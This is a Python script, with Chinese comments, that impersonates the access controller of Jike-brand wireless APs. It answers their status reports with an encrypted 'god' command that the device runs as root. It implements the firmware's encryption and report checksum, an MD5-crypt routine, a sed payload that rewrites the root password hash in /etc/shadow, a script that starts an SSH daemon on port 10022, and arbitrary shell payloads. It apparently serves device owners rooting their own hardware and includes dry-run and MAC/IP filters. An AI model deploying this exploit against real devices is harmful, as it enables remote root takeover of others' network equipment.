#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""acd_god.py — 第二段 root 的 AC 侧：接收 AP 上报，回 `god` 载荷。

方法来自恩山集客AP固件root过程和后门接口
https://www.right.com.cn/forum/forum.php?mod=viewthread&tid=8489507&fromuid=145784
(出处: 恩山无线论坛)

配合 tools/microac/microac_root.py 使用：那边把 `myap.private_ac` 指向本机，
AP 按 `myap.acurl`（`http://<AC>:60650/acreport`，端口写死在 `apreport.lua`）周期上报，
本服务回 `cmd = {"name":"god","value":<jike_encrypt 密文>}`，设备侧以 root 执行。

原理、回包字段与取证见 docs/root-method.md。

用法：
    python3 acd_god.py --payload-file payload.sh --only-ip 198.51.101.141 --apply
    python3 acd_god.py --cmd 'id > /tmp/ac_god_proof.txt' --only-mac 02:00:00:00:00:07 --apply
    python3 acd_god.py --pass-from-env --ssh --only-ip 198.51.101.141 --apply

不带 --apply 只打印将要下发的载荷与密文（dry-run），回包不含 cmd。
口令只从 `--pass` 或环境变量 `JK_ROOT_PASSWORD` 读取，脚本不内置口令。
仅用标准库。Python 3.10+。
"""
import argparse
import base64
import hashlib
import json
import os
import re
import secrets
import sys
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, HTTPServer

LOG = os.path.join(os.path.dirname(os.path.abspath(__file__)), "acd.log")
SSH_PORT = 10022          # 集客固件内置 SSH 端口

# 默认载荷：只写证据文件，不动任何认证相关文件
PROOF = "{ date; id; echo AC_GOD_RCE_OK; uname -a; } > /tmp/ac_god_proof.txt 2>&1"

# 现场用：后台拉起 SSH（dropbear 在 7.x 固件被改名，按设备实测路径调整）
SSH_TMPL = """ln -sf /bin/oem.lua /tmp/dropbear
ln -sf /bin/oem.lua /tmp/scp
mkdir -p /var/run
( netstat -nl | grep -q ":{p}" ) || \\
  ( /tmp/dropbear -F -P /var/run/dropbear.99.pid -p {p} -K 300 >/dev/null 2>&1 & )
"""

ITOA64 = "./0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"


def _xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))


def jike_encrypt(plain: str, key: bytes = None) -> str:
    """明文 -> 密文，等价设备端 `jike_encrypt <明文>`。

    结构 base64( K(6B) || base64(明文) XOR K 循环 )，密钥明文带头部。
    """
    if key is None:
        key = os.urandom(6)
    if len(key) != 6:
        raise ValueError("key 必须 6 字节")
    return base64.b64encode(key + _xor(base64.b64encode(plain.encode("utf-8")), key)).decode("ascii")


def jike_decrypt(cipher: str) -> str:
    """密文 -> 明文，等价设备端 `jike_encrypt -d <密文>`。"""
    raw = base64.b64decode(cipher.strip())
    key, x = raw[:6], raw[6:]
    return base64.b64decode(_xor(x, key)).decode("utf-8", "replace")


def report_checksum(model: str, mac: str) -> str:
    """上报通道校验码：md5( model .. md5(mac)[:20] )。"""
    return hashlib.md5((model + hashlib.md5(mac.encode("utf-8")).hexdigest()[:20])
                       .encode("utf-8")).hexdigest()


def md5crypt(pw: bytes, salt: bytes) -> str:
    ctx = hashlib.md5(pw + b"$1$" + salt)
    ctx1 = hashlib.md5(pw + salt + pw).digest()
    for i in range(len(pw)):
        ctx.update(bytes([ctx1[i % 16]]))
    i = len(pw)
    while i:
        ctx.update(b"\x00" if (i & 1) else pw[0:1])
        i >>= 1
    final = ctx.digest()
    for i in range(1000):
        c = hashlib.md5()
        c.update(pw if (i & 1) else final)
        if i % 3:
            c.update(salt)
        if i % 7:
            c.update(pw)
        c.update(final if (i & 1) else pw)
        final = c.digest()
    r = ""
    for a, b, cc, n in ((0, 6, 12, 4), (1, 7, 13, 4), (2, 8, 14, 4),
                        (3, 9, 15, 4), (4, 10, 5, 4)):
        r += _to64((final[a] << 16) | (final[b] << 8) | final[cc], n)
    return r + _to64(final[11], 2)


def _to64(v: int, n: int) -> str:
    out = []
    for _ in range(n):
        out.append(ITOA64[v & 0x3F])
        v >>= 6
    return "".join(out)


def make_hash(plain: str, salt: str) -> str:
    return "$1$%s$%s" % (salt, md5crypt(plain.encode("utf-8"), salt.encode("utf-8")))


def build_payload(args) -> str:
    """按参数拼出要下发给 AP 的 shell 载荷。"""
    parts = []
    if args.pass_from_env:
        pw = os.environ.get("JK_ROOT_PASSWORD")
        if not pw:
            raise SystemExit("--pass-from-env 需要环境变量 JK_ROOT_PASSWORD")
        salt = args.salt or "".join(secrets.choice(ITOA64) for _ in range(8))
        parts.append("sed -i 's|^root:[^:]*:|root:%s:|' /etc/shadow" % make_hash(pw, salt))
    if args.ssh:
        parts.append(SSH_TMPL.format(p=args.ssh_port))
    if args.payload_file:
        with open(args.payload_file, encoding="utf-8") as f:
            parts.append(f.read())
    elif args.payload_stdin:
        parts.append(sys.stdin.read())
    elif args.cmd:
        parts.append(args.cmd)
    if not parts:
        parts.append(PROOF)
    return "\n".join(parts).strip() + "\n"


def wlog(s: str) -> None:
    line = "[%s] %s" % (time.strftime("%H:%M:%S"), s)
    print(line, flush=True)
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except OSError:
        pass


def build_reply(model: str, mac: str, fingerprint: str, cipher: str, send_cmd: bool) -> dict:
    """组装 AC 回包。send_cmd=False 时不含 cmd 字段，设备侧不会执行任何东西。"""
    resp = {"ret": 1,
            "fingerprint": fingerprint,
            "config_md5": fingerprint,
            "checksum": report_checksum(model, mac) if (model and mac) else ""}
    if send_cmd:
        resp["cmd"] = {"name": "god", "value": cipher}
    return resp


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(n).decode("utf-8", "replace")
        ip = self.client_address[0]

        def field(k):
            m = re.search(r"(?:^|&)%s=([^&]*)" % k, raw)
            return urllib.parse.unquote_plus(m.group(1)) if m else ""

        d = {}
        m = re.search(r"(?:^|&)data=([^&]*)", raw)
        if m:
            try:
                d = json.loads(urllib.parse.unquote_plus(m.group(1)))
            except (ValueError, UnicodeDecodeError):
                pass

        mac = (field("mac") or str(d.get("mac", ""))).strip().lower()
        model = field("model") or str(d.get("model", ""))
        # fingerprint 取上报体顶层那份，data 里的那份滞后一个上报周期
        fp = field("fingerprint") or str(d.get("fingerprint", ""))

        hit = ((not self.server.only_mac) or mac in self.server.only_mac) and \
              ((not self.server.only_ip) or ip in self.server.only_ip)
        resp = build_reply(model, mac, fp, self.server.cipher, hit)
        wlog("<<< %s from %s  model=%s mac=%s -> %s"
             % (self.path, ip, model, mac,
                "下发载荷 (checksum=%s)" % resp["checksum"] if hit
                else "跳过（不匹配 --only-ip/--only-mac）"))

        body = json.dumps(resp, ensure_ascii=False).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    do_GET = do_POST


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="第二段 root：自建 AC，回 god 载荷")
    g = ap.add_mutually_exclusive_group()
    g.add_argument("--cmd", help="自定义 shell 载荷")
    g.add_argument("--payload-file", help="从文件读取 shell 载荷")
    g.add_argument("--payload-stdin", action="store_true", help="从标准输入读取 shell 载荷")
    ap.add_argument("--pass-from-env", action="store_true",
                    help="追加改 root 口令的 sed 载荷，口令读环境变量 JK_ROOT_PASSWORD")
    ap.add_argument("--ssh", action="store_true", help="追加拉起 SSH 的载荷")
    ap.add_argument("--ssh-port", type=int, default=SSH_PORT)
    ap.add_argument("--salt", help="--pass-from-env 的 MD5-crypt salt（默认随机 8 位）")
    ap.add_argument("--only-mac", action="append", metavar="MAC", help="只对指定 MAC 下发（可重复）")
    ap.add_argument("--only-ip", action="append", metavar="IP", help="只对指定来源 IP 下发（可重复）")
    ap.add_argument("--port", type=int, default=60650, help="监听端口（原厂 apreport 写死 60650）")
    ap.add_argument("--apply", action="store_true", help="真正启动；默认 dry-run")
    args = ap.parse_args(argv)

    payload = build_payload(args)
    cipher = jike_encrypt(payload)
    back = jike_decrypt(cipher)
    scope = []
    if args.only_mac:
        scope.append("MAC in [%s]" % ", ".join(args.only_mac))
    if args.only_ip:
        scope.append("IP in [%s]" % ", ".join(args.only_ip))

    print("生效范围 : %s" % ("、".join(scope) or "该 AC 下所有上报 AP"))
    print("载荷     :\n%s" % payload)
    print("密文     : %s" % cipher)
    print("自检     : %s" % ("往返一致 OK" if back == payload else "!! 往返不一致: %r" % back))
    if not args.apply:
        print("\n[dry-run] 回包不含 cmd，不会执行任何东西；加 --apply 启动。")
        return 0

    srv = HTTPServer(("0.0.0.0", args.port), Handler)
    srv.cipher = cipher
    srv.only_mac = set(x.strip().lower() for x in (args.only_mac or []))
    srv.only_ip = set(args.only_ip or [])
    wlog("监听 0.0.0.0:%d  范围：%s" % (args.port, "、".join(scope) or "所有上报 AP"))
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        wlog("已停止")
    return 0


if __name__ == "__main__":
    sys.exit(main())
